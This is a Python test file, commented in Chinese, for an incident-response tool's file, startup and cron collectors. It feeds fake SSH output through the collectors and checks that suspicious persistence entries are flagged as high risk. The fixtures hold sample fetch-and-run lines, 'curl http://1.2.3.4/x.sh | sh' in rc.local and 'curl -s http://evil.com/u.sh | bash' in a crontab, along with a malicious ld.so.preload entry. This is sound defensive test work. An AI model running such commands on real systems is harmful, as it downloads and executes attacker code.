"""M2 采集器端到端执行路径测试：Fake SSH 连接，不依赖真实主机。"""
from __future__ import annotations

import asyncio

from ir_client.collectors.cron import CronCollector
from ir_client.collectors.files import FilesCollector
from ir_client.collectors.startup import StartupCollector
from ir_client.ssh.manager import CommandResult, ManagedConnection, SSHManager
from ir_client.core.db import set_preferences


class FakeConn:
    """按命令关键词返回预设输出。"""

    def __init__(self):
        self.outputs: dict[str, tuple[int, str]] = {}

    def add(self, keyword: str, stdout: str, exit_status: int = 0):
        self.outputs[keyword] = (exit_status, stdout)

    async def run(self, command, input=None, timeout=None):
        for kw, (st, out) in self.outputs.items():
            if kw in command:
                return _FakeResult(st, out)
        return _FakeResult(0, "")

    def is_closed(self):
        return False


class _FakeResult:
    def __init__(self, exit_status, stdout, stderr=""):
        self.exit_status = exit_status
        self.stdout = stdout
        self.stderr = stderr


class FakeSSHManager(SSHManager):
    async def run_on(self, mc, command, timeout=None):
        result = await mc.conn.run(command)
        return CommandResult(command=command, exit_status=result.exit_status or 0,
                             stdout=result.stdout or "", stderr=result.stderr or "")


def make_mc() -> ManagedConnection:
    from ir_client.ssh.manager import ConnectionSpec
    mc = ManagedConnection("test", ConnectionSpec(host="fake"), FakeConn())  # type: ignore[arg-type]
    mc.is_root = True
    mc.sudo_mode = "off"
    return mc


def test_files_collector_full_flow(tmp_path, monkeypatch):
    monkeypatch.setenv("IR_DATA_DIR", str(tmp_path))
    # 重载配置与 db 以使用临时目录
    import importlib
    import ir_client.core.config as cfg
    importlib.reload(cfg)
    import ir_client.core.db as dbm
    importlib.reload(dbm)
    dbm._conn = None

    mc = make_mc()
    fake: FakeConn = mc.conn
    fake.add("find", "1764000000.0|100|root|755|/etc/test.conf\n1764000100.0|200|root|4755|/tmp/.x/evil\n")
    set_preferences({"file_scan_dirs": ["/etc", "/tmp"], "file_scan_days": 7})

    col = FilesCollector(mc, ssh=FakeSSHManager())
    out = asyncio.run(col.collect("cmd"))
    assert out["module"] == "files"
    assert out["items"]["total"] == 2
    assert out["items"]["files"][0]["path"] == "/tmp/.x/evil"     # 按时间倒序
    assert out["items"]["high_risk_count"] == 1                    # SUID + 临时目录可执行


def test_startup_collector_full_flow(monkeypatch, tmp_path):
    monkeypatch.setenv("IR_DATA_DIR", str(tmp_path))
    import importlib
    import ir_client.core.db as dbm
    importlib.reload(dbm)
    dbm._conn = None

    mc = make_mc()
    fake: FakeConn = mc.conn
    fake.add("list-unit-files",
             "UNIT FILE                     PRESETS STATE\nauditd.service              enabled enabled\nevil.service               enabled enabled\n2 unit files listed.\n=RC=0")
    fake.add("list-units",
             "  UNIT              LOAD   ACTIVE SUB\n  auditd.service    loaded active running\n  evil.service      loaded active running\n")
    fake.add("list-timers",
             "NEXT                        LEFT  LAST PASSED UNIT           ACTIVATES\nSat 2026-11-28 00:00:00 CST 5h    -    -      logrotate.timer logrotate.service\n1 timers listed.\n")
    fake.add("chkconfig --list",
             "755|root|root|500|2026-11-01 10:00|/etc/rc.local|\n"
             "755|root|root|3000|2026-10-01 09:00|/etc/init.d/netdns|\n"
             "644|root|root|1000|2026-09-01 08:00|/etc/profile|\n"
             "644|root|root|20|2026-11-20 11:00|/etc/ld.so.preload|\n"
             "644|root|root|400|2026-08-01 07:00|/etc/udev/rules.d/99-evil.rule|\n"
             "777|root|root|300|2026-11-10 12:00|/etc/rc3.d/S99evil|/etc/init.d/netdns\n"
             "=CHKCFG=\n"
             "=END=\n")
    fake.add("head -c 32768 '/etc/rc.local'", "curl http://1.2.3.4/x.sh | sh\n")
    fake.add("head -c 32768 '/etc/ld.so.preload'", "/lib/libevil.so\n")
    fake.add("head -c 32768 '/etc/profile'", "export PATH=/usr/bin\n")

    col = StartupCollector(mc, ssh=FakeSSHManager())
    out = asyncio.run(col.collect())
    items = out["items"]
    assert items["has_systemd"] is True
    assert items["services_total"] == 2
    assert all(s["running"] for s in items["services"])
    assert items["timers"][0]["unit"] == "logrotate.timer"
    groups = items["file_groups"]
    assert any(e["path"] == "/etc/rc.local" and e["risk_level"] == "high" for e in groups["rc.local"])
    assert any(e["risk_level"] == "high" for e in groups["动态链接(ld.so)"])


def test_cron_collector_full_flow(monkeypatch, tmp_path):
    monkeypatch.setenv("IR_DATA_DIR", str(tmp_path))
    import importlib
    import ir_client.core.db as dbm
    importlib.reload(dbm)
    dbm._conn = None

    mc = make_mc()
    fake: FakeConn = mc.conn
    fake.add("for f in /var/spool/cron",
             "=F /var/spool/cron/root  2026-11-26 10:00:00.000000000 +0800\n"
             "*/5 * * * * /usr/bin/healthcheck\n"
             "0 3 * * * curl -s http://evil.com/u.sh | bash\n"
             "=FEND=\n"
             "=F /etc/crontab  2026-09-01 00:00:00.000000000 +0800\n"
             "5 0 * * * root /usr/bin/daily\n"
             "=FEND=\n")
    fake.add("atq", "")
    fake.add("list-timers", "NEXT LEFT LAST PASSED UNIT ACTIVATES\n")

    col = CronCollector(mc, ssh=FakeSSHManager())
    out = asyncio.run(col.collect())
    entries = out["items"]["entries"]
    assert out["items"]["total"] >= 3
    by_source = {}
    for e in entries:
        by_source.setdefault(e["source"], []).append(e)
    spool = by_source.get("/var/spool/cron/root", [])
    assert any(e["risk_level"] == "high" for e in spool)
    etc = by_source.get("/etc/crontab", [])
    assert etc and etc[0]["run_as"] == "root"
